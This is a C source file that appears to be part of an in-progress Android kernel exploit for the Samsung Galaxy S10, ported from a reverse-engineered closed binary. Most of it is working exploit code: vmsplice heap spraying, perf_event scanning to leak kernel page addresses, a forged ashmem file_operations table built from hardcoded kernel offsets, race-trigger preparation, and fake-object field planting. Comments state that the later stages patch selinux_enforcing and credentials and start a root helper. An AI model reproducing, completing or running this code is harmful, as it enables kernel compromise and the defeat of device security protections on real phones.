#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"
/*
 * S10-native stage2 RW proof (ported scaffold).
 *
 * Goal (when armed): hijack ashmem fops via pselect/futex route, READ
 * selinux_enforcing through configfs arb-read, RESTORE original fops, exit.
 * NO cred/selinux/defex writes.
 *
 * Status: S10-native prep is NOT complete. The 4.19 ref KernelSnitch prep is
 * incompatible with S10 (proven on-device: mm_struct leak failed). This file
 * exists as the guarded integration point for S10 perf-spray prep + fops
 * hijack/readback/restore. It must fail closed until prep is implemented.
 */
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <fcntl.h>
#include <stdlib.h>
#include <linux/perf_event.h>
int get_slide_from_tracefs(uint64_t *slide_out, int *ok_out);
int open_ashmem_compat(char *path_out, size_t path_out_sz);
int run_s10_candidate_validate(uint64_t slide);

/* Ported from fn_run_phy 0x5118+ (S10-native groom/scan skeleton).
 * NOT ARMED. This documents the sequence; running requires:
 *  - validated candidate from stage1
 *  - controlled pipe+vmsplice page placement
 *  - fake fops page contents verified
 *  - readback-only hijack+restore gate
 */

int run_stage2_groom_setup_probe_s10(uint64_t slide){
    (void)slide;
    logx("[stage2-s10] groom-setup probe (safe): pipe/mmap/perf only, no vmsplice, no hijack");

    char apath[256]={0};
    int afd = open_ashmem_compat(apath,sizeof(apath));
    if(afd < 0){ logx("[-] ashmem open failed %d", errno); return 2; }
    int dupfd = fcntl(afd, F_DUPFD_CLOEXEC, 200);
    if(dupfd < 0) dupfd = afd;
    logx("[+] ashmem fd=%d dup=%d", afd, dupfd);

    /* pipe setup (matches 0x5128..0x5160 shape) */
    int pfdp[2] = {-1,-1};
    if(pipe(pfdp)!=0){ logx("[-] pipe failed %d", errno); close(dupfd); if(dupfd!=afd) close(afd); return 3; }
    int r = fcntl(pfdp[0], F_SETPIPE_SZ, 0x10000);
    int r2= fcntl(pfdp[1], F_SETPIPE_SZ, 0x10000);
    logx("[+] pipe fds=%d,%d setsz=%d,%d", pfdp[0], pfdp[1], r, r2);

    /* spray mapping (matches 0x519c..0x51d4) */
    void *spray = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if(spray == MAP_FAILED){ logx("[-] mmap failed %d", errno); close(pfdp[0]); close(pfdp[1]); close(dupfd); if(dupfd!=afd) close(afd); return 4; }
    memset(spray, 0x41, 0x2000);
    logx("[+] spray mmap=%p len=0x2000", spray);

    /* perf attr (exact raw bytes, proven) */
    uint8_t attr_raw[0x88]; memset(attr_raw,0,sizeof(attr_raw));
    *(uint32_t*)(attr_raw + 0x00) = 0;
    *(uint32_t*)(attr_raw + 0x04) = 0x88;
    *(uint64_t*)(attr_raw + 0x08) = 0;
    *(uint64_t*)(attr_raw + 0x10) = 40000;
    *(uint64_t*)(attr_raw + 0x18) = 0x40001;
    *(uint64_t*)(attr_raw + 0x28) = 0x51;
    *(uint32_t*)(attr_raw + 0x30) = 1;
    *(uint64_t*)(attr_raw + 0x60) = 0x7fffffff;
    long perf_fd = syscall(241, attr_raw, 0, -1, -1, 0);
    if(perf_fd < 0){ logx("[-] perf_event_open failed %d", errno); munmap(spray,0x2000); close(pfdp[0]); close(pfdp[1]); close(dupfd); if(dupfd!=afd) close(afd); return 5; }
    size_t map_sz = 0x41000;
    void *pmap = mmap(NULL, map_sz, PROT_READ|PROT_WRITE, MAP_SHARED, (int)perf_fd, 0);
    if(pmap == MAP_FAILED){ logx("[-] perf mmap failed %d", errno); close((int)perf_fd); munmap(spray,0x2000); close(pfdp[0]); close(pfdp[1]); close(dupfd); if(dupfd!=afd) close(afd); return 6; }
    logx("[+] perf fd=%ld mmap=%p", perf_fd, pmap);

    /* cleanup only - no vmsplice, no hijack */
    munmap(pmap, map_sz);
    close((int)perf_fd);
    munmap(spray, 0x2000);
    close(pfdp[0]); close(pfdp[1]);
    close(dupfd); if(dupfd!=afd) close(afd);
    logx("[*] groom-setup probe complete (safe, no vmsplice/hijack)");
    return 0;
}


/* Armed groom+scan (no hijack). Requires explicit risk flag.
 * Ports fn_run_phy 0x5128..0x5650 shape: pipe + mmap + vmsplice + perf scan.
 */

/*
 * S10-native page prep (no hijack): builds fake fops/waiter payload in a
 * user page, vmsplices it into a pipe (so kernel holds it), scans perf to
 * find the kernel direct-map address of the spliced page.
 *
 * This replaces ref KernelSnitch prep for S10.
 */
int run_s10_native_page_prep(uint64_t slide, int armed, uint64_t *page_base_out){
    if(page_base_out) *page_base_out = 0;
    if(!armed){
        logx("[-] page-prep requires --i-accept-reboot-risk");
        return 40;
    }
    logx("[s10-prep] armed page-prep (no hijack) slide=0x%llx", (unsigned long long)slide);

    uint64_t runtime_text = 0xffffff8008080000ULL + slide;
    /* addresses we need */
    uint64_t ashmem_fops = runtime_text + (0x019ccb78ULL); /* from target */
    uint64_t ashmem_misc_fops = runtime_text + (0x04bbb048ULL);
    uint64_t init_task = runtime_text + (0x029a9780ULL);
    (void)ashmem_fops; (void)ashmem_misc_fops; (void)init_task;

    /* spray buffer = 2 pages */
    void *buf = mmap(NULL, 0x4000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if(buf==MAP_FAILED){ logx("[-] mmap %d", errno); return 41; }
    memset(buf, 0, 0x4000);

    /* minimal fake fops table at FOPS_OFF (0x1000) - just enough for readback */
    /* We don't know the exact fops layout needed for S10; keep as marker for now. */
    uint64_t *fops = (uint64_t*)((uint8_t*)buf + 0x1000);
    /* fill with noop_llseek as safe default */
    uint64_t noop = runtime_text + (0x0020b474ULL);
    for(int i=0;i<64;i++) fops[i]=noop;
    /* set read/write-like slots to configfs handlers (same as ref uses) */
    /* read @ +0x10 (FOPS_READ_OFF) = configfs_read_file */
    fops[0x10/8] = runtime_text + (0x002be7c4ULL);
    /* write @ +0x18 */
    fops[0x18/8] = runtime_text + (0x002becc4ULL);
    /* read_iter @ +0x20 */
    fops[0x20/8] = runtime_text + (0x002be7c4ULL);
    /* write_iter @ +0x28 */
    fops[0x28/8] = runtime_text + (0x002becc4ULL);
    /* ioctl @ +0x48 */
    fops[0x48/8] = runtime_text + (0x01046684ULL);
    /* compat_ioctl @ +0x50 */
    fops[0x50/8] = runtime_text + (0x01046edcULL);
    /* mmap @ +0x58 */
    fops[0x58/8] = runtime_text + (0x01046f34ULL);
    /* open @ +0x68 */
    fops[0x68/8] = runtime_text + (0x010470a4ULL);
    /* release @ +0x78 */
    fops[0x78/8] = runtime_text + (0x01047124ULL);
    /* splice_read @ +0xc0 */
    fops[0xc0/8] = runtime_text + (0x0024f2d4ULL);
    /* show_fdinfo @ +0xd8 */
    fops[0xd8/8] = runtime_text + (0x01045e78ULL);

    logx("[s10-prep] payload built (fake fops at buf+0x1000)");

    /* vmsplice into pipe */
    int pfdp[2]={-1,-1};
    if(pipe(pfdp)!=0){ munmap(buf,0x4000); return 42; }
    fcntl(pfdp[0], F_SETPIPE_SZ, 0x10000);
    fcntl(pfdp[1], F_SETPIPE_SZ, 0x10000);
    struct iovec iov; iov.iov_base = buf; iov.iov_len = 0x4000;
    ssize_t vs = vmsplice(pfdp[1], &iov, 1, 0);
    logx("[s10-prep] vmsplice=%zd errno=%d", vs, errno);
    if(vs <= 0){ munmap(buf,0x4000); close(pfdp[0]); close(pfdp[1]); return 43; }

    /* perf scan to find page */
    char apath[256]={0}; int afd=open_ashmem_compat(apath,sizeof(apath));
    if(afd<0){ munmap(buf,0x4000); close(pfdp[0]); close(pfdp[1]); return 44; }
    int dupfd=fcntl(afd,F_DUPFD_CLOEXEC,200); if(dupfd<0) dupfd=afd;

    uint8_t attr_raw[0x88]; memset(attr_raw,0,sizeof(attr_raw));
    *(uint32_t*)(attr_raw + 0x00) = 0; *(uint32_t*)(attr_raw + 0x04) = 0x88;
    *(uint64_t*)(attr_raw + 0x08) = 0; *(uint64_t*)(attr_raw + 0x10) = 40000;
    *(uint64_t*)(attr_raw + 0x18) = 0x40001; *(uint64_t*)(attr_raw + 0x28) = 0x51;
    *(uint32_t*)(attr_raw + 0x30) = 1; *(uint64_t*)(attr_raw + 0x60) = 0x7fffffff;
    long perf_fd=syscall(241,attr_raw,0,-1,-1,0);
    if(perf_fd<0){ close(dupfd); if(dupfd!=afd) close(afd); munmap(buf,0x4000); close(pfdp[0]); close(pfdp[1]); return 45; }
    size_t map_sz=0x41000; void *pmap=mmap(NULL,map_sz,PROT_READ|PROT_WRITE,MAP_SHARED,(int)perf_fd,0);
    if(pmap==MAP_FAILED){ close((int)perf_fd); close(dupfd); if(dupfd!=afd) close(afd); munmap(buf,0x4000); close(pfdp[0]); close(pfdp[1]); return 46; }
    struct perf_event_mmap_page *meta=(struct perf_event_mmap_page*)pmap;
    uint8_t *data=(uint8_t*)pmap+meta->data_offset; uint64_t data_sz=meta->data_size; if(!data_sz) data_sz=map_sz-meta->data_offset;
    ioctl((int)perf_fd,PERF_EVENT_IOC_RESET,0); ioctl((int)perf_fd,PERF_EVENT_IOC_ENABLE,0);
    uint64_t slot_page[512]; uint32_t slot_cnt[512]; memset(slot_page,0,sizeof(slot_page)); memset(slot_cnt,0,sizeof(slot_cnt));
    uint8_t one=0;
    for(uint32_t iter=0; iter<15000; iter++){
        for(int k=0;k<16;k++) (void)pread(afd,&one,1,0);
        __sync_synchronize();
        uint64_t head=meta->data_head, tail=meta->data_tail; __sync_synchronize();
        while(tail+sizeof(struct perf_event_header)<=head){
            struct perf_event_header h; uint64_t off=tail&(data_sz-1);
            if(off+sizeof(h)<=data_sz) memcpy(&h,data+off,sizeof(h)); else { size_t f=data_sz-off; memcpy(&h,data+off,f); memcpy(((uint8_t*)&h)+f,data,sizeof(h)-f); }
            if(h.size<sizeof(h)||tail+h.size>head) break;
            if(h.type==PERF_RECORD_SAMPLE && h.size>=sizeof(h)+8){
                uint32_t words=(h.size-sizeof(h))/8; if(words>128) words=128;
                for(uint32_t wi=0; wi<words; wi++){
                    uint64_t val=0; uint64_t pos=tail+sizeof(h)+(uint64_t)wi*8; uint64_t o2=pos&(data_sz-1);
                    if(o2+8<=data_sz) memcpy(&val,data+o2,8); else { size_t f=data_sz-o2; memcpy(&val,data+o2,f); memcpy(((uint8_t*)&val)+f,data,8-f); }
                    if((val>>36)==0xffffffcULL){ uint64_t page=val&~0xfffULL; uint32_t hash=(uint32_t)((page>>12)&0x1ff);
                        for(uint32_t probe=0; probe<512; probe++){ uint32_t idx=(hash+probe)&0x1ff;
                            if(slot_cnt[idx]==0){ slot_page[idx]=page; slot_cnt[idx]=1; break; }
                            if(slot_page[idx]==page){ if(slot_cnt[idx]!=0xffffffffu) slot_cnt[idx]++; break; }
                        }
                    }
                }
            }
            tail+=h.size;
        }
        meta->data_tail=tail;
    }
    ioctl((int)perf_fd,PERF_EVENT_IOC_DISABLE,0);

    uint64_t best=0; uint32_t bestc=0;
    for(int i=0;i<512;i++){ if(slot_cnt[i]>bestc){bestc=slot_cnt[i]; best=slot_page[i];} }
    logx("[s10-prep] best_page=0x%016llx count=%u", (unsigned long long)best, bestc);

    /* NOTE: we do NOT know if this is our sprayed page vs unrelated. Real closed
     * binary validates by reading back content through pipe/RW. We leave page
     * pinned in pipe and return best as candidate only. */
    if(page_base_out) *page_base_out = best;

    /* cleanup perf+ashmem but keep pipe+buf mapped? no - cleanup for safety */
    munmap(pmap,map_sz); close((int)perf_fd); close(dupfd); if(dupfd!=afd) close(afd);
    /* drain pipe */
    int fl=fcntl(pfdp[0],F_GETFL,0); fcntl(pfdp[0],F_SETFL,fl|O_NONBLOCK); char drain[256]; while(read(pfdp[0],drain,sizeof(drain))>0){} fcntl(pfdp[0],F_SETFL,fl);
    close(pfdp[0]); close(pfdp[1]); munmap(buf,0x4000);
    logx("[s10-prep] complete (no hijack). candidate only; NOT a controlled-page proof.");
    return best ? 0 : 47;
}

int run_stage2_groom_scan_s10(uint64_t slide, int armed){
    if(!armed){
        logx("[-] groom-scan requires --i-accept-reboot-risk (no hijack, but vmsplice touches kernel heap)");
        return 32;
    }
    logx("[stage2-s10] ARMED groom-scan (no hijack) slide=0x%llx", (unsigned long long)slide);

    char apath[256]={0};
    int afd = open_ashmem_compat(apath,sizeof(apath));
    if(afd < 0){ logx("[-] ashmem open failed %d", errno); return 2; }
    int dupfd = fcntl(afd, F_DUPFD_CLOEXEC, 200);
    if(dupfd < 0) dupfd = afd;

    int pfdp[2]={-1,-1};
    if(pipe(pfdp)!=0){ logx("[-] pipe failed %d", errno); return 3; }
    fcntl(pfdp[0], F_SETPIPE_SZ, 0x10000);
    fcntl(pfdp[1], F_SETPIPE_SZ, 0x10000);
    /* closed binary also did F_GETPIPE_SZ-ish/fcntl(4,0x800) */
    fcntl(pfdp[0], F_SETPIPE_SZ, 0x800);

    void *spray = mmap(NULL, 0x2000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if(spray==MAP_FAILED){ logx("[-] mmap %d", errno); return 4; }
    memset(spray, 0x41, 0x2000);

    struct iovec iov; iov.iov_base = spray; iov.iov_len = 0x1f40; /* matches disasm */

    uint8_t attr_raw[0x88]; memset(attr_raw,0,sizeof(attr_raw));
    *(uint32_t*)(attr_raw + 0x00) = 0;
    *(uint32_t*)(attr_raw + 0x04) = 0x88;
    *(uint64_t*)(attr_raw + 0x08) = 0;
    *(uint64_t*)(attr_raw + 0x10) = 40000;
    *(uint64_t*)(attr_raw + 0x18) = 0x40001;
    *(uint64_t*)(attr_raw + 0x28) = 0x51;
    *(uint32_t*)(attr_raw + 0x30) = 1;
    *(uint64_t*)(attr_raw + 0x60) = 0x7fffffff;

    uint64_t slot_page[512]; uint32_t slot_cnt[512]; memset(slot_page,0,sizeof(slot_page)); memset(slot_cnt,0,sizeof(slot_cnt));
    uint64_t samples=0;

    for(int round=0; round<4; round++){
        long perf_fd = syscall(241, attr_raw, 0, -1, -1, 0);
        if(perf_fd < 0){ logx("[-] perf_event_open %d", errno); break; }
        size_t map_sz = 0x41000;
        void *pmap = mmap(NULL, map_sz, PROT_READ|PROT_WRITE, MAP_SHARED, (int)perf_fd, 0);
        if(pmap==MAP_FAILED){ close((int)perf_fd); logx("[-] perf mmap %d", errno); break; }
        struct perf_event_mmap_page *meta = (struct perf_event_mmap_page*)pmap;
        uint8_t *data = (uint8_t*)pmap + meta->data_offset;
        uint64_t data_sz = meta->data_size; if(!data_sz) data_sz = map_sz - meta->data_offset;
        ioctl((int)perf_fd, PERF_EVENT_IOC_RESET, 0);
        ioctl((int)perf_fd, PERF_EVENT_IOC_ENABLE, 0);

        /* vmsplice spray */
        ssize_t vs = vmsplice(pfdp[1], &iov, 1, 0);
        logx("[groom] round=%d vmsplice=%zd errno=%d", round, vs, errno);

        uint8_t one=0;
        for(uint32_t iter=0; iter<12000; iter++){
            for(int k=0;k<16;k++) (void)pread(afd,&one,1,0);
            __sync_synchronize();
            uint64_t head=meta->data_head, tail=meta->data_tail; __sync_synchronize();
            while (tail + sizeof(struct perf_event_header) <= head) {
                struct perf_event_header h; uint64_t off = tail & (data_sz - 1);
                if (off + sizeof(h) <= data_sz) memcpy(&h, data+off, sizeof(h));
                else { size_t f=data_sz-off; memcpy(&h,data+off,f); memcpy(((uint8_t*)&h)+f,data,sizeof(h)-f); }
                if (h.size < sizeof(h) || tail+h.size > head) break;
                if (h.type == PERF_RECORD_SAMPLE && h.size >= sizeof(h)+8) {
                    samples++;
                    uint32_t words=(h.size-sizeof(h))/8; if(words>128) words=128;
                    for(uint32_t wi=0; wi<words; wi++){
                        uint64_t val=0; uint64_t pos=tail+sizeof(h)+(uint64_t)wi*8; uint64_t o2=pos&(data_sz-1);
                        if(o2+8<=data_sz) memcpy(&val,data+o2,8); else { size_t f=data_sz-o2; memcpy(&val,data+o2,f); memcpy(((uint8_t*)&val)+f,data,8-f); }
                        if((val>>36)==0xffffffcULL){
                            uint64_t page=val&~0xfffULL; uint32_t hash=(uint32_t)((page>>12)&0x1ff);
                            for(uint32_t probe=0; probe<512; probe++){
                                uint32_t idx=(hash+probe)&0x1ff;
                                if(slot_cnt[idx]==0){ slot_page[idx]=page; slot_cnt[idx]=1; break; }
                                if(slot_page[idx]==page){ if(slot_cnt[idx]!=0xffffffffu) slot_cnt[idx]++; break; }
                            }
                        }
                    }
                }
                tail += h.size;
            }
            meta->data_tail = tail;
        }

        /* drain pipe (nonblocking) */
        int fl = fcntl(pfdp[0], F_GETFL, 0);
        fcntl(pfdp[0], F_SETFL, fl | O_NONBLOCK);
        char drain[256];
        while(read(pfdp[0], drain, sizeof(drain)) > 0) {}
        fcntl(pfdp[0], F_SETFL, fl);

        ioctl((int)perf_fd, PERF_EVENT_IOC_DISABLE, 0);
        munmap(pmap,map_sz);
        close((int)perf_fd);
    }

    /* report */
    for(int t=0;t<8;t++){
        int bi=-1; uint32_t bc=0; for(int i=0;i<512;i++) if(slot_cnt[i]>bc){bc=slot_cnt[i];bi=i;}
        if(bi<0||bc==0) break;
        logx("[groom-cand] top[%d]=0x%016llx count=%u", t, (unsigned long long)slot_page[bi], bc);
        slot_cnt[bi]=0;
    }
    logx("[*] groom-scan complete samples=%llu (no hijack)", (unsigned long long)samples);

    munmap(spray,0x2000); close(pfdp[0]); close(pfdp[1]); close(dupfd); if(dupfd!=afd) close(afd);
    return 0;
}


/*
 * GhostLock slowf trigger (ported from fn_run_phy 0x5c2c..0x5e60).
 * GATED: do not run on target unless you accept reboot risk.
 * Sequence:
 *  - open /data/local/tmp/.slowf O_RDWR|O_CREAT 0644
 *  - fill 0x1000 bytes 0x5a, pwrite at offsets 0,0x80000,...,0x780000
 *  - fsync + posix_fadvise(DONTNEED)
 *  - mmap 0x10000 PROT_NONE MAP_PRIVATE|MAP_ANON
 *  - mmap 16x 0x1000 PROT_READ MAP_PRIVATE|MAP_FIXED from fd at stepped offsets
 */

/*
 * Fire loop skeleton (ported from fn_run_phy 0x6a88..0x6e1c).
 * NOT ARMED. This is the post-slowf/groom trigger: plant fake object fields
 * into the spray page, signal worker thread, wait timing window, check if
 * target pointer was overwritten (fire ok/missed).
 *
 * Key state (globals in closed binary):
 *  - page base/ptrs at 0xe000+e48/e50/e58/e60/e68
 *  - counters/flags at 0x10000+ed0/ed4/ec8, 0x19000+f44/b34/b38/f40
 *  - worker thread created with pthread_create(entry=0x8904)
 */

/*
 * Post-fire verification (ported from fn_run_phy 0x6e1c..0x6ef8).
 * After trigger, the closed binary checks the planted page for the expected
 * overwrite. Only if this matches does it proceed to hijacked ioctl/pwrite RW.
 */
/* Plant fields (ported from fn_run_phy 0x6af8..0x6b4c). Gated. */
static void s10_plant_page_fields(unsigned char *page1, unsigned char *page2,
                                  uint64_t v_e60, uint64_t v_e68, uint64_t v_e58)
{
    /* page1 is buf+0x1000, page2 is buf+0x2000 mirror in closed binary */
    memset(page1 + 0x618, 0, 0x18); /* clear region */
    memcpy(page1 + 0x620, &v_e60, 8);
    memcpy(page1 + 0x628, &v_e68, 8);
    memset(page1 + 0x630, 0, 8);
    uint64_t one = 1;
    memcpy(page1 + 0x728, &one, 8);
    memset(page1 + 0x768, 0, 8);
    memset(page1 + 0x730, 0, 16);
    memset(page1 + 0x860, 0, 8);
    memset(page1 + 0xc20, 0, 8);
    memset(page1 + 0xc30, 0, 8);
    memcpy(page1 + 0x618, &one, 8);
    /* mirror into page2 */
    memcpy(page2 + 0x618, page1 + 0x618, 0x1000 - 0x618);
    (void)v_e58;
}

static int s10_post_fire_verify(uint64_t *page_words, uint64_t want_a, uint64_t want_b, uint32_t fd){
    /* page_words points to mapped spray page base (user-side mirror) */
    uint64_t got_a = 0, got_b = 0;
    memcpy(&got_a, (uint8_t*)page_words + 0x1f, sizeof(got_a));
    memcpy(&got_b, (uint8_t*)page_words + 0x2f, sizeof(got_b));
    logx("[phy] post-fire [q]=%016llx [q+10]=%016llx want=%016llx/%016llx fd=%d",
         (unsigned long long)got_a, (unsigned long long)got_b,
         (unsigned long long)want_a, (unsigned long long)want_b, fd);
    return (got_a == want_a && got_b == want_b) ? 1 : 0;
}

/*
 * Post-fire hijacked RW (ported from fn_run_phy 0x6ec0..0x6fb0).
 * GATED. After fire verified:
 *  - open fresh ashmem
 *  - ioctl(fresh, ASHMEM_SET_NAME, name_buf)   (0x41007701)
 *  - ioctl(hijacked_dup, ASHMEM_SET_NAME, name_buf)
 *  - pwrite(hijacked_dup, &fml_val, 4, 0)
 *  - readback via pwrite+read path per closed binary
 */
int run_s10_post_fire_rw_gated(int armed, int hijacked_fd, const char *name_buf, uint32_t fml_val){
    if(!armed){ logx("[-] post-fire rw not armed"); return 80; }
    (void)hijacked_fd; (void)name_buf; (void)fml_val;
    logx("[-] post-fire rw skeleton (gated): ioctl fresh/hijacked SET_NAME then pwrite/readback");
    logx("    readback: pwrite/pread at computed offsets (magic-len), verify, then restore fops");
    logx("    after proof only: patch selinux_enforcing/cred/defex, start S10 Root helper");
    return 81;
}

/*
 * Fire loop skeleton (ported from fn_run_phy 0x6a88..0x6ef8).
 * NOT ARMED. Structure:
 *  - pthread_create worker (0x8904)
 *  - for attempt in 0..N:
 *      - plant fake object fields into spray page (memcpy 0x1000)
 *      - store flags/counters
 *      - sched_setattr/yield timing window via clock_gettime loop
 *      - clear planted marker
 *      - wait for worker signal / timeout
 *      - check post-fire overwrite; if match -> fire ok
 *  - on miss: "fire missed; parking"
 */
int run_s10_fire_loop_skeleton(int armed){
    if(!armed){ logx("[-] fire loop not armed"); return 60; }
    logx("[-] fire loop skeleton only (RE port in progress) - refusing to run");
    logx("    sequence: plant fields -> sched_setattr syscall -> timed wait -> check [x+0x1f]/[x+0x2f] overwrite");
    logx("    post-fire verify function ported; trigger/wait not armed");
    return 61;
}


/* Ported from fn_run_phy 0x5eb4..0x6040: socketpair + setsockopt + pipe fill + thread create. */
int run_s10_trigger_stage_setup(int armed){
    if(!armed){ logx("[-] trigger stage setup requires --i-accept-reboot-risk"); return 70; }
    int sv[2] = {-1,-1};
    if(socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0){ logx("[-] socketpair %d", errno); return 71; }
    int one = 0x1000;
    setsockopt(sv[0], SOL_SOCKET, 7 /*SO_SNDBUF*/, &one, sizeof(one));
    setsockopt(sv[1], SOL_SOCKET, 8 /*SO_RCVBUF*/, &one, sizeof(one));
    int flags = fcntl(sv[0], F_GETFL, 0);
    fcntl(sv[0], F_SETFL, flags | O_NONBLOCK);

    unsigned char pbuf[0x1000]; memset(pbuf, 0x41, sizeof(pbuf));
    ssize_t total = 0;
    for(;;){
        ssize_t n = write(sv[0], pbuf, sizeof(pbuf));
        if(n <= 0) break;
        total += n;
    }
    logx("[+] spray socket filled total=%zd errno=%d", total, errno);

    void *g = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if(g == MAP_FAILED){ logx("[-] mmap globals %d", errno); close(sv[0]); close(sv[1]); return 72; }
    logx("[+] trigger globals mapped=%p sv=%d,%d (thread create/fire not armed)", g, sv[0], sv[1]);
    /* pthread_create(worker=0x8904) and fire loop not run here */
    (void)g;
    return 0;
}

int run_s10_slowf_trigger_prep(int armed){
    if(!armed){ logx("[-] slowf trigger requires --i-accept-reboot-risk"); return 50; }
    const char *path = "/data/local/tmp/.slowf";
    int fd = open(path, O_RDWR|O_CREAT|O_CLOEXEC, 0644);
    if(fd < 0){ logx("[-] open %s failed %d", path, errno); return 51; }
    unsigned char *buf = (unsigned char*)malloc(0x1000);
    if(!buf){ close(fd); return 52; }
    memset(buf, 0x5a, 0x1000);
    for(int i=0;i<16;i++){
        off_t off = (off_t)i * 0x80000;
        ssize_t w = pwrite(fd, buf, 0x1000, off);
        if(w != 0x1000){ logx("[-] pwrite off=0x%llx rc=%zd err=%d", (unsigned long long)off, w, errno); }
    }
    fsync(fd);
    posix_fadvise(fd, 0, 0, POSIX_FADV_DONTNEED);
    void *base = mmap(NULL, 0x10000, PROT_NONE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if(base == MAP_FAILED){ logx("[-] mmap base failed %d", errno); free(buf); close(fd); return 53; }
    for(int i=0;i<16;i++){
        off_t off = (off_t)i * 0x80000;
        void *at = (uint8_t*)base + (size_t)i * 0x1000;
        void *m = mmap(at, 0x1000, PROT_READ, MAP_PRIVATE|MAP_FIXED, fd, off);
        if(m == MAP_FAILED) logx("[-] mmap fixed i=%d err=%d", i, errno);
    }
    posix_fadvise(fd, 0, 0, POSIX_FADV_DONTNEED);
    close(fd);
    free(buf);
    logx("[+] slowf trigger prep done base=%p (NOT fired)", base);
    return 0;
}

int run_stage2_groom_probe_s10(uint64_t slide) {
    logx("[stage2-s10] groom-probe (NOT ARMED) slide=0x%llx", (unsigned long long)slide);
    logx("[stage2-s10] planned sequence (from fn_run_phy):");
    logx("  1) pipe() + fcntl(F_SETPIPE_SZ) 0x10000");
    logx("  2) mmap(0x2000) spray buffer");
    logx("  3) vmsplice payload pages into pipe");
    logx("  4) perf+pread scan to locate placed page/candidate");
    logx("  5) validate candidate pointers (+0x1f/+0x618/+0x728/+0x830/+0xc20)");
    logx("  6) plant fake fops/struct only in mapped user page");
    logx("  7) hijack ashmem fops -> read selinux_enforcing -> restore (readback-only)");
    logx("[stage2-s10] refusing: groom/trigger not ported to safe runnable form yet");
    return 31;
}

int run_stage2_rw_proof_s10(uint64_t slide) {
    logx("[stage2-s10] slide=0x%llx (tracefs)", (unsigned long long)slide);
    logx("[stage2-s10] S10-native prep integration point:");
    logx("  - stage1 perf-spray candidates: OK (proven)");
    logx("  - vmsplice groom+scan: OK (proven)");
    logx("  - fops hijack route (pselect/futex): compiled, readback-only patched");
    logx("  - cfg_rw S10 blob format: ported");
    logx("  - MISSING: S10-native controlled-page leak/prep (ref uses KernelSnitch mm_struct leak which fails on S10).");
    logx("[stage2-s10] refusing: cannot arm hijack without controlled kernel page base (would be blind).");
    return 30;
}
